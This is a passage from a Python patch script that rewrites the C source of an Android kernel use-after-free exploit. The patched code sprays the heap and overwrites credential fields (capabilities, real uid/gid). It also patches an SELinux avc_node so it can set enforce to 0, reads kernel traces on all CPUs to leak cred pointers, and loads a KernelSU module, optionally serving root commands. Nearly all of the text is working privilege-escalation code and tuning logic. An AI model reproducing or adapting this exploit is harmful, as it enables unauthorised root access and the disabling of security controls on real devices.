            printf("[*] child final stage finished (ksu enabled)\n");
#endif
        } else {
            fprintf(stderr, "[-] child final stage did not start in time\n");
        }
        final_stage_ok = saw_final;
        if (!saw_final) {
            if (go >= 0) {
                char q = 'Q';

                (void)!write(go, &q, 1);
            }
        }
    }
'''

CAPS_FAIL_OLD = r'''    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        return 1;
    }
'''

CAPS_FAIL_NEW = r'''    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }
'''

# The capability report grows from {CapEff, CapBnd} to
# {CapEff, CapBnd, CapPrm, ruid, rgid, egid}.  The ambient path needs
# cap_permitted to contain the DAC word AND the real uid/gid to match
# euid/egid: Linux 5.10's __is_setuid(new, old) compares new->euid with
# old->uid (the real uid), so euid 0 over ruid 2000 is treated as a setid
# transition and cancels ambient on exec.
C_REPORT_OLD = r'''        } else if (c == 'C') {
            uint64_t caps[2] = { 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                }
            }
            (void)!write(4, caps, sizeof(caps));
'''

C_REPORT_NEW = r'''        } else if (c == 'C') {
            uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapPrm:");
                    if (p)
                        caps[2] = strtoull(p + 7, NULL, 16);
                    {
                        unsigned a = 0, b = 0, d = 0, e = 0;

                        p = strstr(sb, "\nUid:");
                        if (p && sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4)
                            caps[3] = a;
                        p = strstr(sb, "\nGid:");
                        if (p && sscanf(p + 1, "Gid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4) {
                            caps[4] = a;
                            caps[5] = b;
                        }
                    }
                }
            }
            (void)!write(4, caps, sizeof(caps));
'''

# Parent capability stage: additionally make cap_permitted contain the same
# 0x0005000e0005000e word as cap_effective, so userspace capset() can grow the
# inheritable set and PR_CAP_AMBIENT_RAISE can hand DAC caps to rootcmd
# children.  Fixed-word stores: W@0x2e sets permitted low = 0xe, W@0x32 sets
# permitted low bytes 2/3 = 0x0005 (and its tail zeroes permitted high bytes
# 2/3), so W1 at 0x36 must be re-fired afterwards to restore 0x00050000.
CAPS_LOOP_OLD = r'''    uint64_t caps[2] = { 0, 0 };
    int caps_ok = 0;

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;

        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);
            spray_drain();
        }
        caps[0] = caps[1] = 0;
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1]);
        if (caps[0] == 0x0005000e0005000eULL &&
            (caps[1] & 0xffffULL) == 0x0eULL)
            caps_ok = 1;
    }
'''

CAPS_LOOP_NEW = r'''    uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
    int caps_ok = 0;

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;
        int need_prm = (caps[2] & 0x0005000e0005000eULL) !=
                       0x0005000e0005000eULL;

        /* W@0x2e gives permitted low = 0xe; W@0x32 adds 0x00050000 but its
         * tail zeroes permitted high bytes 2/3, so W1 at 0x36 must follow
         * whenever either store fires. */
        if (need_prm) {
            (void)direct_uaf_write(R + 0x2e, spray_n, spread_ms);
            spray_drain();
            (void)direct_uaf_write(R + 0x32, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||
            need_prm) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);
            spray_drain();
        }
        /* The real uid/gid must match euid/egid, or exec treats the
         * transition as setid-like and cancels ambient: 5.10's
         * __is_setuid() compares new->euid with old->uid (the real uid).
         * The +0x4 zero store also clears gid; +0x18 clears egid (and
         * fsuid, already 0). */
        if (caps[3] != 0) {
            (void)direct_uaf_write_syn(R + 0x4, spray_n, spread_ms);
            spray_drain();
        }
        if (caps[5] != 0) {
            (void)direct_uaf_write_syn(R + 0x18, spray_n, spread_ms);
            spray_drain();
        }
        memset(caps, 0, sizeof(caps));
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx cap_permitted=%#llx "
               "ruid=%llu rgid=%llu egid=%llu\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1],
               (unsigned long long)caps[2], (unsigned long long)caps[3],
               (unsigned long long)caps[4], (unsigned long long)caps[5]);
        if (caps[0] == 0x0005000e0005000eULL &&
            (caps[1] & 0xffffULL) == 0x0eULL &&
            (caps[2] & caps[0]) == caps[0] &&
            caps[3] == 0 && caps[4] == 0 && caps[5] == 0)
            caps_ok = 1;
    }
'''


def die(msg):
    print("[-] patch: " + msg, file=sys.stderr)
    sys.exit(1)


def main():
    os.makedirs(DST, exist_ok=True)
    for rel, name in FILES:
        shutil.copyfile(os.path.join(REF, rel), os.path.join(DST, name))

    path = os.path.join(DST, "exp.c")
    text = open(path).read()

    for old, new in REPL:
        n = text.count(old)
        if n != 1:
            die("expected exactly 1 occurrence, got %d: %r" % (n, old[:70]))
        text = text.replace(old, new)

    # Exact millisecond sleep helper before direct_uaf_write_ex.
    _sleep_old = "static int direct_uaf_write_ex("
    _sleep_new = """/* Timestamp of the last completed UHID input report (the write trigger)
 * so the AVC loop can report real elapsed milliseconds. */
static long g_uaf_trigger_ts_ms;

static void sleep_ms_exact(long ms) {
    if (ms <= 0)
        return;
    struct timespec ts;

    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) != 0 && errno == EINTR) {
    }
}

static int direct_uaf_write_ex("""
    if text.count(_sleep_old) != 1:
        die("direct_uaf_write_ex anchor not found")
    text = text.replace(_sleep_old, _sleep_new)

    # Spray drain before each spray_spread (fixes full kmalloc-2048
    # slab after the first direct_uaf_write_syn).
    _sd_old = (
        "    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);\n"
        "    spray_spread(spray_n, spread_ms, spray_buf);"
    )
    _sd_new = (
        "    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);\n"
        "    spray_drain();\n"
        "    spray_spread(spray_n, spread_ms, spray_buf);"
    )
    if text.count(_sd_old) != 1:
        die("direct_uaf_write_ex spray block not found")
    text = text.replace(_sd_old, _sd_new)

    # ---- multi-CPU spray ----
    _cpu_old = (
        "        } else if (!strcmp(argv[i], \"--cpu\") && i + 1 < argc)\n"
        "            cpu = atoi(argv[++i]);"
    )
    _cpu_new = (
        "        } else if (!strcmp(argv[i], \"--cpu\") && i + 1 < argc) {\n"
        "            char *spec = argv[++i];\n"
        "            char cbuf[64];\n"
        "            strncpy(cbuf, spec, sizeof(cbuf) - 1);\n"
        "            cbuf[sizeof(cbuf) - 1] = 0;\n"
        "            cpu = 0;\n"
        "            char *tok = strtok(cbuf, \",\");\n"
        "            while (tok) {\n"
        "                char *dash = strchr(tok, '-');\n"
        "                if (dash) {\n"
        "                    int a = atoi(tok);\n"
        "                    int b = atoi(dash + 1);\n"
        "                    if (a < 0) a = 0;\n"
        "                    if (b > 7) b = 7;\n"
        "                    for (int c = a; c <= b; c++) cpu |= (1 << c);\n"
        "                } else {\n"
        "                    int c = atoi(tok);\n"
        "                    if (c >= 0 && c < 8) cpu |= (1 << c);\n"
        "                }\n"
        "                tok = strtok(NULL, \",\");\n"
        "            }\n"
        "            if (cpu == 0) cpu = 1;\n"
        "        }"
    )
    if text.count(_cpu_old) != 1:
        die("--cpu block not found")
    text = text.replace(_cpu_old, _cpu_new)

    _sched_old = (
        "        CPU_ZERO(&set);\n"
        "        CPU_SET(cpu, &set);\n"
        "        if (sched_setaffinity(0, sizeof(set), &set) != 0) {"
    )
    _sched_new = (
        "        CPU_ZERO(&set);\n"
        "        for (int c = 0; c < 8; c++) {\n"
        "            if (cpu & (1 << c)) CPU_SET(c, &set);\n"
        "        }\n"
        "        if (sched_setaffinity(0, sizeof(set), &set) != 0) {"
    )
    if text.count(_sched_old) != 1:
        die("sched_setaffinity block not found")
    text = text.replace(_sched_old, _sched_new)

    _spawn_old = (
        "        cpu_set_t set;\n"
        "        close(go[1]);\n"
        "        close(st[0]);\n"
        "        CPU_ZERO(&set);\n"
        "        CPU_SET(cpu, &set);\n"
        "        sched_setaffinity(0, sizeof(set), &set);"
    )
    _spawn_new = (
        "        close(go[1]);\n"
        "        close(st[0]);\n"
        "        (void)cpu;  /* child inherits parent's cpu_set */"
    )
    if text.count(_spawn_old) != 1:
        die("spawn_wait_child block not found")
    text = text.replace(_spawn_old, _spawn_new)

    # Read trace_cred_ptr from all CPUs (--cpu 0-7)
    _tc_old = (
        "        trace_wr(TR_PATH \"/tracing_on\", \"0\");\n"
        "        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);\n"
        "\n"
        "        if (n > 0) {\n"
        "            (void)trace_cred_ptr(raw, n, (int)c);\n"
        "            printf(\"[*] trace pairs=%d\\n\", g_npairs);\n"
        "            if (hello_ok && g_npairs >= 2) {\n"
        "                R = g_pair_cred[0];\n"
        "                child = c;\n"
        "                go = g;\n"
        "                st = s;\n"
        "            }\n"
        "        }\n"
        "    }\n"
        "    free(raw);"
    )

    _tc_new = (
        "        trace_wr(TR_PATH \"/tracing_on\", \"0\");\n"
        "        /* Read trace from all CPUs (--cpu 0-7): trace_pipe_raw is per-CPU. */\n"
        "        for (int _rc = 0; _rc < 8; _rc++) {\n"
        "            long n = trace_read_cpu(_rc, raw, TRACE_BUF_BYTES);\n"
        "            if (n <= 0) continue;\n"
        "            (void)trace_cred_ptr(raw, n, (int)c);\n"
        "            printf(\"[*] trace cpu=%d pairs=%d\\n\", _rc, g_npairs);\n"
        "            if (hello_ok && g_npairs >= 2) {\n"
        "                R = g_pair_cred[0];\n"
        "                child = c;\n"
        "                go = g;\n"
        "                st = s;\n"
        "                break;\n"
        "            }\n"
        "        }\n"
        "    }\n"
        "    free(raw);"
    )

    if text.count(_tc_old) != 1:
        die("trace_read_cpu block not found")
    text = text.replace(_tc_old, _tc_new)

    # Dedup pending cred in g_pair_cred[] (avoid 8 identical ptrs)
    _dedup_old = (
        "                } else if (pending &&\n"
        "                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&\n"
        "                           (site & 0x1fffff) == BLOB_SITE_LOW21) {\n"
        "                    if (g_npairs < 8) {\n"
        "                        g_pair_cred[g_npairs] = pending;\n"
        "                        g_pair_blob[g_npairs] = ptr;\n"
        "                        g_npairs++;\n"
        "                    }\n"
        "                    pending = 0;\n"
        "                }"
    )
    _dedup_new = (
        "                } else if (pending &&\n"
        "                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&\n"
        "                           (site & 0x1fffff) == BLOB_SITE_LOW21) {\n"
        "                    int _dup = 0;\n"
        "                    for (int _k = 0; _k < g_npairs; _k++) {\n"
        "                        if (g_pair_cred[_k] == pending) { _dup = 1; break; }\n"
        "                    }\n"
        "                    if (!_dup && g_npairs < 8) {\n"
        "                        g_pair_cred[g_npairs] = pending;\n"
        "                        g_pair_blob[g_npairs] = ptr;\n"
        "                        g_npairs++;\n"
        "                    }\n"
        "                    pending = 0;\n"
        "                }"
    )
    if text.count(_dedup_old) != 1:
        die("dedup block not found")
    text = text.replace(_dedup_old, _dedup_new)

    # Read trace_avc_ptr from all CPUs (--cpu 0-7)
    _avc_old = (
        "            if (tb) {\n"
        "                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);\n"
        "\n"
        "                /* Without a successful open the write never reaches\n"
        "                 * sel_write_enforce, so any avc allocation in the\n"
        "                 * window belongs to another check and must not be\n"
        "                 * patched. */\n"
        "                if (open_ok && tn > 0)\n"
        "                    node = trace_avc_ptr(tb, (size_t)tn, (int)getpid());\n"
        "                free(tb);\n"
        "            }"
    )

    _avc_new = (
        "            if (tb) {\n"
        "                /* Read trace_pipe_raw from all CPUs: avc_node may be\n"
        "                 * allocated on any CPU (--cpu 0-7). */\n"
        "                for (int _rc = 0; _rc < 8 && !node; _rc++) {\n"
        "                    long tn = trace_read_cpu(_rc, tb, TRACE_BUF_BYTES);\n"
        "                    if (open_ok && tn > 0) {\n"
        "                        unsigned long long _n =\n"
        "                            trace_avc_ptr(tb, (size_t)tn, (int)getpid());\n"
        "                        if (_n) node = _n;\n"
        "                    }\n"
        "                }\n"
        "                free(tb);\n"
        "            }"
    )

    if text.count(_avc_old) != 1:
        die("avc trace block not found")
    text = text.replace(_avc_old, _avc_new)

    # Main dispatch: rootserver + leak + trace subcommands.
    anchor = "    if (argc > 1 && !strcmp(argv[1], \"wait\"))\n        return wait_child_main();\n"
    if text.count(anchor) != 1:
        die("wait-child anchor not found")
    text = text.replace(anchor, anchor + LEAK_CMD)

    # Root command server source.
    fanchor = "/* Final stage of the oracle child: run one diagnostic exec, prove the"
    if text.count(fanchor) != 1:
        die("child_final_stage anchor not found")
    text = text.replace(fanchor, ROOTSERVER_CODE + fanchor)

    # The final stage no longer execs a shell: the patched process becomes
    # the command server in-process, so update the stale comment.
    old_comment = r'''/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, then hand the shell init-owned fds and exec it.
 * Returns only if execl() fails; the caller exits. */'''
    new_comment = r'''/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, restore Enforcing and (when enabled) serve root
 * commands in this same task (no exec, so the patched CapEff survives). */'''
    if text.count(old_comment) != 1:
        die("child_final_stage comment not found")
    text = text.replace(old_comment, new_comment)

    # Multi-candidate avc_node collector.
    fstart = text.index("static unsigned long long trace_avc_ptr")
    fend_marker = "\n    return last;\n}\n"
    fend = text.index(fend_marker, fstart) + len(fend_marker)
    text = text[:fstart] + AVC_FN + text[fend:]

    # Child B stage: prewarmed opens + all candidates.
    bstart = text.index("        } else if (c == 'B') {")
    bend = text.index("        } else if (c == 'R') {", bstart)
    text = text[:bstart] + B_BLOCK + text[bend:]

    # Parent AVC stage: patch candidates newest-first, hard failure path.
    astart = text.index("    int avc_ok = 0;\n")
    aend = text.index(r'    printf("[+] avc: shell setenforce granted\n");',
                      astart)
    text = text[:astart] + AVC_PARENT + text[aend:]

    if text.count(CAPS_FAIL_OLD) != 1:
        die("caps failure block not found")
    text = text.replace(CAPS_FAIL_OLD, CAPS_FAIL_NEW)

    if text.count(C_REPORT_OLD) != 1:
        die("child cap report block not found")
    text = text.replace(C_REPORT_OLD, C_REPORT_NEW)

    if text.count(CAPS_LOOP_OLD) != 1:
        die("parent caps loop not found")
    text = text.replace(CAPS_LOOP_OLD, CAPS_LOOP_NEW)

    if text.count(STEP6_OLD) != 1:
        die("step 6 block not found")
    text = text.replace(STEP6_OLD, STEP6_NEW)

    # ksu_child_stage: read ksud_mode from ksu.cfg and setenv
    _kcs_old = """    char cb[256], mode[16] = "", syms[160] = "";
    unsigned long long slide = 0;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY);
    int n, rc;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %159s", mode, &slide, syms) < 2)
        return;"""
    _kcs_new = """    char cb[1024], mode[16] = "", syms[512] = "", ksm[16] = "";
    unsigned long long slide = 0;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    int n, rc, consumed = 0;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %511s %15s %n", mode, &slide, syms, ksm,
               &consumed) < 2)
        return;
    if (consumed > 0) {
        while (cb[consumed] == ' ' || cb[consumed] == '\\t' ||
               cb[consumed] == '\\n' || cb[consumed] == '\\r')
            consumed++;
        if (cb[consumed] != 0)
            return;
    }
    if (!ksm[0])
        snprintf(ksm, sizeof ksm, "finit_module");
    if (strcmp(ksm, "late-load") != 0 && strcmp(ksm, "finit_module") != 0)
        return;
    setenv("KSUD_MODE", ksm, 1);"""
    if text.count(_kcs_old) == 1:
        text = text.replace(_kcs_old, _kcs_new)
    else:
        die("ksu_child_stage sscanf not found")

    if text.count(STEP9_OLD) != 1:
        die("step 9 block not found")
    text = text.replace(STEP9_OLD, STEP9_NEW)

    # Final stage: restore Enforcing and enter the root command server
    # in-process.  mksh drops euid when euid != uid, and any exec would
    # recompute CapEff against the 0xe bounding set.
    old_exec = r'''    execl("/system/bin/sh", "sh", "-c",
          "id; echo ---; getenforce; echo ---; "
          "cat /proc/self/attr/current; echo ---; "
          "grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' "
          "/proc/self/status",
          (char *)NULL);
'''
    new_exec = r'''    /* Restore Enforcing: with KSU disabled the reference's post-finit_module
     * restore never runs.  fsuid is 0 and the AVC node is permissive, so the
     * owner-DAC open and the security:setenforce check stay allowed. */
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef >= 0) {
            (void)!write(ef, "1", 1);
            close(ef);
        }
    }
    /* Serve root commands from this very process: do not exec.  execl()
     * would recompute the capability sets against cap_bset=0xe and the
     * server would lose CapEff, so call the loop in-process instead.  This
     * task already has euid/fsuid 0 and CapEff=0x0005000e0005000e; its
     * SELinux context and open fds stay valid.  rootserver_main() only
     * returns on quit or the 300 s TTL. */
    /* Legacy rootserver is kept in source but disabled for now.  With it off,
     * emit the final proof and exit immediately instead of keeping the patched
     * process alive serving commands. */
#if DITING_ENABLE_ROOT_SERVER
    rootserver_main();
#else
    rs_proof("CHILD_FINAL");
    fflush(stdout);
#endif
    _exit(0);
'''
    if text.count(old_exec) != 1:
        die("child_final sh execl block not found")
    text = text.replace(old_exec, new_exec)

    # ksu_preprepare_module is already guarded inside AVC_PARENT (the whole
    # AVC stage was replaced above), so only the child call remains here.

    kchild = "    ksu_child_stage();\n"
    if text.count(kchild) != 1:
        die("ksu_child_stage call not found")
    text = text.replace(kchild, "#ifndef NO_KSU\n" + kchild + "#endif\n")

    # shared garnet-diting KSU symbol table / module defaults (REPORT section 6.3).
    syms_old = '"/data/local/tmp/ko-syms-5.15.178.txt"'
    syms_new = '"/data/local/tmp/ko-syms-5.10.246-garnet-diting.txt"'
    if text.count(syms_old) != 2:
        die("exp syms default occurrences: %d" % text.count(syms_old))
    text = text.replace(syms_old, syms_new)

    usage_old = r'''        "  Needs /data/local/tmp/ksu-a13.ko and the 5.15.178 symbol table\n"
        "  (default /data/local/tmp/ko-syms-5.15.178.txt, --syms overrides).\n",'''
    usage_new = r'''        "  Needs /data/local/tmp/ksu-a12.ko and the 5.10.246 symbol table\n"
        "  (default /data/local/tmp/ko-syms-5.10.246-garnet-diting.txt, --syms overrides).\n",'''
    if text.count(usage_old) != 1:
        die("exp usage block not found")
    text = text.replace(usage_old, usage_new)

    # Timing 1: after trace_reset, before tracing_on 1; after tracing_on 1; before tracing_on 0
    _t1_old = (
        "            trace_reset();\n"
        "            trace_wr(TR_PATH \"/tracing_on\", \"1\");\n"
        "            (void)!write(efd, \"0\", 1);\n"
        "            close(efd);\n"
        "            efd = -1;\n"
        "            trace_wr(TR_PATH \"/tracing_on\", \"0\");"
    )
    _t1_new = (
        "            trace_reset();\n"
        "            usleep(10000);\n"
        "            trace_wr(TR_PATH \"/tracing_on\", \"1\");\n"
        "            usleep(1000);\n"
        "            (void)!write(efd, \"0\", 1);\n"
        "            close(efd);\n"
        "            efd = -1;\n"
        "            usleep(5000);\n"
        "            trace_wr(TR_PATH \"/tracing_on\", \"0\");\n"
        "            usleep(5000);"
    )
    if text.count(_t1_old) != 1:
        die("timing1 (B) block not found")
    text = text.replace(_t1_old, _t1_new)

    # Timing 2: between direct_uaf_write and write(go, "R")
    _t2_old = (
        "                (void)direct_uaf_write(rb.cand[ci] + 28, spray_n, spread_ms);\n"
        "                spray_drain();\n"
        "                if (write(go, \"R\", 1) != 1)"
    )
    _t2_new = (
        "                (void)direct_uaf_write(rb.cand[ci] + 28, spray_n, spread_ms);\n"
        "                spray_drain();\n"
        "                usleep(50000);\n"
        "                if (write(go, \"R\", 1) != 1)"
    )
    if text.count(_t2_old) == 1:
        text = text.replace(_t2_old, _t2_new)
    # else: the all-cand sweep already has its own usleep(20000) between
    # writes and the R check; _t2_old is intentionally absent.

    # Timing 3: in 'R' — after write("0") and before selinux_enforce_now()
    _t3_old = (
        "            if (ef >= 0) {\n"
        "                (void)!write(ef, \"0\", 1);\n"
        "                close(ef);\n"
        "            }\n"
        "            enf = (uint32_t)selinux_enforce_now();"
    )
    _t3_new = (
        "            if (ef >= 0) {\n"
        "                (void)!write(ef, \"0\", 1);\n"
        "                close(ef);\n"
        "                usleep(20000);\n"
        "            }\n"
        "            enf = (uint32_t)selinux_enforce_now();"
    )
    if text.count(_t3_old) != 1:
        die("timing3 (R) block not found")
    text = text.replace(_t3_old, _t3_new)

    # Keep proof files for the app to read after exit.
    _keep_old = """            unlink(paths[k]);
        }
        unlink("/data/local/tmp/go.flag");"""
    _keep_new = """            /* Keep proof files for the app to read after exit. */
        }
        unlink("/data/local/tmp/go.flag");"""
    if text.count(_keep_old) == 1:
        text = text.replace(_keep_old, _keep_new)

    # patch-delay: add patch_delay_ms default + --patch-delay parse
    _pd_old = """    long spray_n = 4096, spread_ms = 300;
    int cpu = 0;"""
    _pd_new = """    long spray_n = 4096, spread_ms = 300;
    long patch_delay_ms = 30;
    int cpu = 0;"""
    if text.count(_pd_old) == 1:
        text = text.replace(_pd_old, _pd_new)

    _syms_old = """        else if (!strcmp(argv[i], "--syms") && i + 1 < argc)
            syms = argv[++i];"""
    _syms_new = """        else if (!strcmp(argv[i], "--syms") && i + 1 < argc)
            syms = argv[++i];
        else if (!strcmp(argv[i], "--patch-delay") && i + 1 < argc)
            patch_delay_ms = atol(argv[++i]);"""
    if text.count(_syms_old) == 1:
        text = text.replace(_syms_old, _syms_new)

    # avc-mode + attempts
    _am_old = """    long patch_delay_ms = 30;
    int cpu = 0;"""
    _am_new = """    long patch_delay_ms = 30;
    long avc_mode = 0;   /* 0=newest, 1=allcand, 2=percan, 3=classic */
    long ksud_mode = 0;  /* 0=finit_module, 1=late-load */
    long attempts = 4;
    long avc_tries = 0;  /* 0=auto: newest 4, percan 2, hybrid 1 */
    struct avc_sched_entry { int mode; int delay_ms; };
    struct avc_sched_entry avc_sched[32];
    int avc_sched_n = 0;
    int cpu = 0;"""
    if text.count(_am_old) == 1:
        text = text.replace(_am_old, _am_new)

    _am_parse_old = """        else if (!strcmp(argv[i], "--patch-delay") && i + 1 < argc)
            patch_delay_ms = atol(argv[++i]);"""
    _am_parse_new = """        else if (!strcmp(argv[i], "--patch-delay") && i + 1 < argc)
            patch_delay_ms = atol(argv[++i]);
        else if (!strcmp(argv[i], "--avc-mode") && i + 1 < argc) {
            char *m = argv[++i];
            if (!strcmp(m, "newest")) avc_mode = 0;
            else if (!strcmp(m, "allcand")) avc_mode = 1;
            else if (!strcmp(m, "percan")) avc_mode = 2;
            else if (!strcmp(m, "classic")) avc_mode = 3;
        }
        else if (!strcmp(argv[i], "--avc-schedule") && i + 1 < argc) {
            char *sv = argv[++i];
            char *pp = sv;
            while (*pp && avc_sched_n < 32) {
                char *cm = strchr(pp, ',');
                size_t tl = cm ? (size_t)(cm - pp) : strlen(pp);
                char tk[64];
                if (tl >= sizeof(tk)) tl = sizeof(tk) - 1;
                memcpy(tk, pp, tl);
                tk[tl] = 0;
                int md = -1;
                long rp = 1;
                int dm = 0;
                char *cl = strchr(tk, ':');
                if (cl) {
                    *cl = 0;
                    rp = atol(cl + 1);
                    if (rp < 1) rp = 1;
                    if (rp > 32) rp = 32;
                    char *dl = strchr(cl + 1, ':');
                    if (dl) { *dl = 0; dm = atoi(dl + 1); }
                }
                if (!strcmp(tk, "newest")) md = 0;
                else if (!strcmp(tk, "allcand")) md = 1;
                else if (!strcmp(tk, "percan")) md = 2;
                else if (!strcmp(tk, "classic")) md = 3;
                if (md >= 0) {
                    for (long rr = 0; rr < rp && avc_sched_n < 32; rr++) {
                        avc_sched[avc_sched_n].mode = md;
                        avc_sched[avc_sched_n].delay_ms = dm;
                        avc_sched_n++;
                    }
                }
                if (!cm) break;
                pp = cm + 1;
            }
        }
        else if (!strcmp(argv[i], "--attempts") && i + 1 < argc)
            attempts = atol(argv[++i]);
        else if (!strcmp(argv[i], "--avc-rounds") && i + 1 < argc)
            attempts = atol(argv[++i]);
        else if (!strcmp(argv[i], "--avc-tries") && i + 1 < argc)
            avc_tries = atol(argv[++i]);
        else if (!strcmp(argv[i], "--ksud-mode") && i + 1 < argc) {
            char *m = argv[++i];
            if (!strcmp(m, "finit_module")) ksud_mode = 0;
            else if (!strcmp(m, "late-load")) ksud_mode = 1;
        }"""
    if text.count(_am_parse_old) == 1:
        text = text.replace(_am_parse_old, _am_parse_new)

    # switch AVC mode block
    _sw_old = r"""        /* Pick the newest candidate (last allocated): security:setenforce
         * is checked after file:write, so the newest avc_node is the one
         * we need.  Patch only it to avoid touching a file:write node
         * that may carry extended permissions (xp_node).  Retry up to 4
         * rounds (fresh B trigger) if the newest is not setenforce. */
        {
            int rep_n = (int)(rb.ncand > 8 ? 8 : rb.ncand);
            int ci = rep_n - 1;

            (void)direct_uaf_write(rb.cand[ci] + 28, spray_n, spread_ms);
            spray_drain();
            usleep(patch_delay_ms * 1000);
            if (write(go, "R", 1) != 1)
                break;
            if (read_full(st, &enf, sizeof(enf)) != 0)
                break;
            printf("[*] avc: newest-cand[%d] enforce=%u\n", ci, enf);
            if (enf == 0)
                avc_ok = 1;
        }
        if (!avc_ok)
            continue;
        break;"""
    _sw_new = r"""        /* AVC mode dispatch:
         *   0 = newest (patch newest cand only)
         *   1 = allcand (patch all candidates then R)
         *   2 = percan (per-candidate retry with R)
         *   3 = classic (single node, upstream style)
         * In hybrid mode (--avc-schedule) every scheduled entry gets its
         * own fresh AVC candidate(s) and runs the same mode logic as a
         * standalone mode: a failed stage invalidates the key fields
         * (ssid/tsid) of every candidate it received, so the next B
         * trigger misses the cache and allocates a new avc_node at a new
         * address.  Candidates are never cached or reused. */
        {
            int rep_n = (int)(rb.ncand > 8 ? 8 : rb.ncand);
            int cur_mode = avc_mode;
            int cur_delay = patch_delay_ms;
            int hybrid = avc_sched_n > 0;
            if (hybrid) {
                int fresh_n = 0;

                if (rep_n <= 0 || !rb.cand[0]) {
                    printf("[-] avc: no candidate node\n");
                    break;
                }
                for (int k = 0; k < rep_n; k++) {
                    uint64_t p = rb.cand[k];
                    int seen = 0;

                    if (!p)
                        continue;
                    for (int u = 0; u < avc_used_n; u++)
                        if (avc_used[u] == p) {
                            seen = 1;
                            break;
                        }
                    if (seen) {
                        printf("[*] avc: skip previously used candidate "
                               "%#llx\n", (unsigned long long)p);
                        continue;
                    }
                    rb.cand[fresh_n++] = p;
                    if (avc_used_n < 128)
                        avc_used[avc_used_n++] = p;
                }
                if (!fresh_n) {
                    printf("[-] avc: no fresh candidate node\n");
                    break;
                }
                rb.ncand = (uint32_t)fresh_n;
                rep_n = fresh_n;
                avc_pending_n = 0;
            }
            if (avc_sched_n > 0) {
                int idx = (round < avc_sched_n) ? round : (avc_sched_n - 1);
                cur_mode = avc_sched[idx].mode;
                if (avc_sched[idx].delay_ms >= 0)
                    cur_delay = avc_sched[idx].delay_ms;
            }
            if (cur_delay < 0)   cur_delay = 0;
            if (cur_delay > 500) cur_delay = 500;
            if (avc_sched_n > 0)
